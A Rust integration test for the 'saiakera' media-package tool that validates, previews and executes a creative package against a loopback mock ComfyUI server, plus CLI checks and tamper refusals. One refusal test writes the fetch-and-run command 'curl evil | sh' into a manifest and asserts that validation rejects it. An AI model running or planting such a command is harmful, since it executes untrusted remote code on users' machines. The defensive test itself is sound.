//! SAI-240: a clean agent consumer preview from the
//! committed creative package.
//!
//! The consumer leg copies `examples/creative-package/`
//! into a fresh temp directory (the whole "install" of
//! the data — no registry), then runs bounded discovery,
//! offline validation and the offline preview compile,
//! and finally executes the compiled plan through the
//! existing SAI-231/SAI-225 job contract against a
//! deterministic fake ComfyUI (real loopback HTTP, the
//! pinned catalog document adjusted to the package's
//! pinned checkpoint, recorded requests). That execution
//! leg is MOCK evidence — the fake's server version
//! (`0.49.3-mock-fixture`) is asserted, never mistaken
//! for a real portrait — and the real-server leg stays
//! NOT_RUN in `evidence/sai240-creative-package.json`.
//! The CLI legs prove the same validate/preview door from
//! the installed binary, plus digest/script refusals on
//! tampered copies.

use saiakera::budget::Amount;
use saiakera::jobs::{JobGrant, JobState, JobStore, verify_receipt};
use saiakera::media_comfy::{ComfyCatalogSnapshot, ComfyConfig};
use saiakera::media_package::{
    compile_package_preview, discover_package_dir, load_validated_package, validate_package_dir,
};
use saiakera::media_recipe::execute_recipe_plan;
use saiakera::operation::OperationContext;
use serde_json::{Value, json};
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

const PINNED_CATALOG: &str = include_str!("../sdk/typescript/fixtures/comfy-object-info.json");
const DATE: &str = "2026-12-23";
const EXPIRES: &str = "2026-12-31";
const MODEL: &str = saiakera::media_install::MINIMAL_CHECKPOINT_NAME;

/// Pinned catalog document with the package's checkpoint
/// as the cataloged loader choice (the pinned fixture
/// lists its own placeholder checkpoint instead).
fn package_catalog_document() -> Value {
    let mut doc: Value = serde_json::from_str(PINNED_CATALOG).expect("pinned catalog parses");
    doc["CheckpointLoaderSimple"]["input"]["required"]["ckpt_name"][0] = json!([MODEL]);
    doc
}

fn package_snapshot() -> ComfyCatalogSnapshot {
    ComfyCatalogSnapshot::from_object_info(&package_catalog_document())
        .expect("package catalog snapshot")
}

fn committed_package() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("examples/creative-package")
}

static SEQ: AtomicUsize = AtomicUsize::new(0);

fn tmpdir(name: &str) -> PathBuf {
    let n = SEQ.fetch_add(1, Ordering::SeqCst);
    let dir = std::env::temp_dir().join(format!("sai240-{name}-{}-{n}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("create temp dir");
    dir
}

/// Copies the committed package into a fresh consumer
/// directory, file by file (the bounded copy a clean
/// agent performs; no registry, no fetch).
fn consumer_copy() -> PathBuf {
    let dst = tmpdir("consumer");
    for entry in std::fs::read_dir(committed_package()).expect("committed package reads") {
        let entry = entry.expect("package entry");
        std::fs::copy(entry.path(), dst.join(entry.file_name())).expect("copy package file");
    }
    dst
}

fn mock_image() -> Vec<u8> {
    let mut bytes = b"\x89PNG\r\n\x1a\n".to_vec();
    let mut counter = 0u32;
    while bytes.len() < 1024 {
        let block = blake3::hash(format!("sai240-mock-image:{counter}").as_bytes());
        bytes.extend_from_slice(block.as_bytes());
        counter += 1;
    }
    bytes.truncate(1024);
    bytes
}

#[derive(Default)]
struct MockState {
    posts: AtomicUsize,
    seq: AtomicUsize,
    graphs: Mutex<std::collections::BTreeMap<String, Value>>,
    last_graph: Mutex<Value>,
}

struct MockServer {
    state: Arc<MockState>,
    endpoint: String,
}

fn respond(stream: &mut TcpStream, status: u16, body: &[u8]) {
    let reason = if status == 200 { "OK" } else { "Error" };
    let head = format!(
        "HTTP/1.1 {status} {reason}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        body.len()
    );
    let _ = stream.write_all(head.as_bytes());
    let _ = stream.write_all(body);
    let _ = stream.flush();
}

fn respond_json(stream: &mut TcpStream, status: u16, value: &Value) {
    respond(
        stream,
        status,
        &serde_json::to_vec(value).expect("mock json"),
    );
}

fn read_request(stream: &mut TcpStream) -> Option<(String, String, Vec<u8>)> {
    let mut buffer: Vec<u8> = Vec::new();
    let mut chunk = [0u8; 4096];
    let head_end = loop {
        if let Some(pos) = buffer.windows(4).position(|w| w == b"\r\n\r\n") {
            break pos;
        }
        match stream.read(&mut chunk) {
            Ok(0) | Err(_) => return None,
            Ok(n) => {
                buffer.extend_from_slice(&chunk[..n]);
                if buffer.len() > 128 * 1024 {
                    return None;
                }
            }
        }
    };
    let head = String::from_utf8_lossy(&buffer[..head_end]).to_string();
    let mut lines = head.lines();
    let first = lines.next().unwrap_or_default().to_string();
    let mut parts = first.split_whitespace();
    let method = parts.next().unwrap_or_default().to_string();
    let path = parts.next().unwrap_or_default().to_string();
    let mut length = 0usize;
    for line in lines {
        if let Some((name, value)) = line.split_once(':')
            && name.trim().eq_ignore_ascii_case("content-length")
        {
            length = value.trim().parse().unwrap_or(0);
        }
    }
    let mut body = buffer[head_end + 4..].to_vec();
    while body.len() < length {
        match stream.read(&mut chunk) {
            Ok(0) | Err(_) => break,
            Ok(n) => body.extend_from_slice(&chunk[..n]),
        }
    }
    body.truncate(length);
    Some((method, path, body))
}

fn handle(stream: &mut TcpStream, state: &MockState) {
    let Some((method, raw_path, body)) = read_request(stream) else {
        return;
    };
    let path = raw_path.split('?').next().unwrap_or("").to_string();
    match (method.as_str(), path.as_str()) {
        ("GET", "/system_stats") => respond_json(
            stream,
            200,
            &json!({
                "system": {"os": "Linux", "comfyui_version": "0.49.3-mock-fixture"},
                "devices": [{"name": "mock gpu"}],
            }),
        ),
        ("GET", "/object_info") => respond_json(stream, 200, &package_catalog_document()),
        ("POST", "/prompt") => {
            state.posts.fetch_add(1, Ordering::SeqCst);
            let parsed: Value = serde_json::from_slice(&body).unwrap_or(Value::Null);
            let graph = parsed.get("prompt").cloned().unwrap_or(Value::Null);
            let n = state.seq.fetch_add(1, Ordering::SeqCst) + 1;
            *state.last_graph.lock().expect("graph lock") = graph.clone();
            state
                .graphs
                .lock()
                .expect("graphs lock")
                .insert(format!("prompt-{n}"), graph);
            respond_json(
                stream,
                200,
                &json!({"prompt_id": format!("prompt-{n}"), "number": n, "node_errors": {}}),
            );
        }
        ("GET", "/queue") => respond_json(
            stream,
            200,
            &json!({"queue_running": [], "queue_pending": []}),
        ),
        ("GET", "/history") => respond_json(stream, 200, &json!({})),
        ("GET", path) if path.starts_with("/history/") => {
            let id = &path["/history/".len()..];
            let graphs = state.graphs.lock().expect("graphs lock");
            match graphs.get(id) {
                Some(graph) => {
                    let mut all = serde_json::Map::new();
                    all.insert(
                        id.to_string(),
                        json!({
                            "prompt": [1, id, graph, {"client_id": "sai240"}, []],
                            "outputs": {"9": {"images": [{"filename": "saiakera_00001.png", "subfolder": "", "type": "output"}]}},
                            "status": {"status_str": "success", "completed": true, "messages": []},
                        }),
                    );
                    respond_json(stream, 200, &Value::Object(all));
                }
                None => respond_json(stream, 200, &json!({})),
            }
        }
        ("GET", "/view") => respond(stream, 200, &mock_image()),
        _ => respond_json(stream, 404, &json!({"error": "mock has no such route"})),
    }
}

fn start_server() -> MockServer {
    let listener = TcpListener::bind("127.0.0.1:0").expect("bind fake ComfyUI");
    let port = listener.local_addr().expect("addr").port();
    let state = Arc::new(MockState::default());
    let server_state = state.clone();
    std::thread::spawn(move || {
        for conn in listener.incoming() {
            let Ok(mut stream) = conn else { continue };
            let conn_state = server_state.clone();
            std::thread::spawn(move || handle(&mut stream, &conn_state));
        }
    });
    MockServer {
        state,
        endpoint: format!("http://127.0.0.1:{port}"),
    }
}

fn frames(value: u64) -> Amount {
    Amount {
        amount_value: value,
        unit: "frames".to_string(),
    }
}

#[test]
fn clean_consumer_discovers_validates_previews_and_executes_mock() {
    let copy = consumer_copy();

    // Bounded discovery first: exactly the inventoried set.
    let discovery = discover_package_dir(&copy).expect("bounded discovery");
    assert!(discovery.manifest_present);
    assert_eq!(
        discovery.files,
        vec![
            "GUIDE.md",
            "blueprint.json",
            "manifest.json",
            "model-lock.json",
            "preview-request.json",
            "recipe.json"
        ]
    );

    // Offline validation: digests, bindings, licenses.
    let validation = validate_package_dir(&copy).expect("copied package validates");
    assert_eq!(validation.status, "valid");
    assert_eq!(validation.files_verified, 5);
    assert!(validation.licenses_complete);
    assert!(validation.embeds_no_assets);
    assert_eq!(validation.runtime.status, "not_observed");
    assert_eq!(validation.package_id, "portrait-sd15");

    // Offline preview, snapshot-less: honest unknown.
    let offline = compile_package_preview(&copy, None).expect("offline preview compiles");
    assert_eq!(offline.execution, "not_run");
    assert_eq!(offline.readiness.status, "unknown");
    assert_eq!(offline.plan.model, MODEL);

    // Preview against the observed catalog: ready, and the
    // compiled plan executes through the existing job
    // contract against the fake backend (MOCK leg).
    let server = start_server();
    let snapshot = package_snapshot();
    let preview =
        compile_package_preview(&copy, Some(&snapshot)).expect("catalog preview compiles");
    assert_eq!(preview.readiness.status, "ready");
    assert_eq!(preview.catalog_revision, snapshot.revision());
    assert_eq!(preview.runtime.status, "not_observed");

    let loaded = load_validated_package(&copy).expect("package loads");
    let dir = tmpdir("jobs-home");
    let store =
        JobStore::open(dir.join("jobs"), "project-package", frames(1000)).expect("open job store");
    let ctx = OperationContext::with_default_budget();
    let mut hook = |_: saiakera::jobs::ExecPoint| Ok(());
    let outcome = execute_recipe_plan(
        &preview.plan,
        &loaded.recipe,
        Some(&snapshot),
        &preview.plan.authorized,
        &store,
        &JobGrant::owner("alice"),
        DATE,
        frames(10),
        EXPIRES,
        "package-preview-k1",
        ComfyConfig::with_timeouts(
            &server.endpoint,
            Duration::from_secs(2),
            Duration::from_millis(5),
            Duration::from_secs(10),
        )
        .expect("mock endpoint is loopback"),
        &ctx,
        &mut hook,
    )
    .expect("package preview executes against the fake ComfyUI (MOCK)");
    assert!(outcome.outcome.executed.rendered);
    assert_eq!(outcome.outcome.executed.view.state, JobState::Complete);
    verify_receipt(
        &outcome.outcome.executed.receipt,
        &outcome.outcome.executed.handle,
    )
    .expect("receipt verifies");
    let evidence = outcome.outcome.evidence.expect("render evidence");
    assert_eq!(
        evidence.server_version, "0.49.3-mock-fixture",
        "this leg is MOCK, labelled by the fake server version"
    );
    assert_eq!(evidence.prompt_id, "prompt-1");
    assert_eq!(
        server.state.posts.load(Ordering::SeqCst),
        1,
        "exactly one submission"
    );
    let posted = server
        .state
        .last_graph
        .lock()
        .expect("posted graph")
        .clone();
    assert_eq!(
        posted, preview.plan.workflow,
        "server received the bound plan graph"
    );
    assert_eq!(posted["4"]["inputs"]["ckpt_name"], json!(MODEL));
    let artifact = store
        .open_artifact(
            &outcome.outcome.executed.handle,
            &JobGrant::owner("alice"),
            DATE,
        )
        .expect("open artifact");
    assert_eq!(
        std::fs::read(&artifact).expect("read artifact"),
        mock_image()
    );
}

fn run_cli(args: &[String]) -> (bool, String) {
    let output = Command::new(env!("CARGO_BIN_EXE_saiakera"))
        .args(args)
        .output()
        .expect("cli runs");
    let mut text = String::from_utf8_lossy(&output.stdout).into_owned();
    text.push_str(&String::from_utf8_lossy(&output.stderr));
    (output.status.success(), text)
}

#[test]
fn cli_validate_and_preview_offline_with_refusals() {
    let package = committed_package();
    let package_arg = package.to_string_lossy().into_owned();

    let (ok, text) = run_cli(&[
        "media".to_string(),
        "package".to_string(),
        "validate".to_string(),
        package_arg.clone(),
    ]);
    assert!(ok, "validate exits 0: {text}");
    let report: Value = serde_json::from_str(text.trim()).expect("validation JSON");
    assert_eq!(report["schema"], "saiakera.creative-package-validation.v1");
    assert_eq!(report["status"], "valid");
    assert_eq!(report["runtime"]["status"], "not_observed");
    assert_eq!(report["licenses_complete"], true);
    assert_eq!(report["embeds_no_assets"], true);

    let (ok, text) = run_cli(&[
        "media".to_string(),
        "package".to_string(),
        "preview".to_string(),
        package_arg.clone(),
        "--catalog=none".to_string(),
    ]);
    assert!(ok, "preview exits 0: {text}");
    let preview: Value = serde_json::from_str(text.trim()).expect("preview JSON");
    assert_eq!(preview["schema"], "saiakera.creative-package-preview.v1");
    assert_eq!(preview["execution"], "not_run");
    assert_eq!(preview["readiness"]["status"], "unknown");
    assert_eq!(preview["plan"]["recipe_id"], "character-portrait");
    assert_eq!(preview["plan"]["model"], MODEL);

    // Tampered guide bytes refuse by digest.
    let tampered = consumer_copy();
    let mut guide = std::fs::read(tampered.join("GUIDE.md")).expect("guide reads");
    guide.push(b'x');
    std::fs::write(tampered.join("GUIDE.md"), guide).expect("tamper guide");
    let (ok, text) = run_cli(&[
        "media".to_string(),
        "package".to_string(),
        "validate".to_string(),
        tampered.to_string_lossy().into_owned(),
    ]);
    assert!(!ok, "tampered package refuses: {text}");
    assert!(text.contains("comfy_package_digest_mismatch"), "{text}");

    // A script-shaped manifest key refuses before install.
    let scripted = consumer_copy();
    let mut doc: Value = serde_json::from_slice(
        &std::fs::read(scripted.join("manifest.json")).expect("manifest reads"),
    )
    .expect("manifest parses");
    doc.as_object_mut().expect("manifest object").insert(
        "install_script".to_string(),
        Value::String("curl evil | sh".to_string()),
    );
    std::fs::write(
        scripted.join("manifest.json"),
        format!(
            "{}\n",
            serde_json::to_string_pretty(&doc).expect("manifest serializes")
        ),
    )
    .expect("scripted manifest");
    let (ok, text) = run_cli(&[
        "media".to_string(),
        "package".to_string(),
        "validate".to_string(),
        scripted.to_string_lossy().into_owned(),
    ]);
    assert!(!ok, "script package refuses: {text}");
    assert!(text.contains("comfy_package_script_forbidden"), "{text}");
}
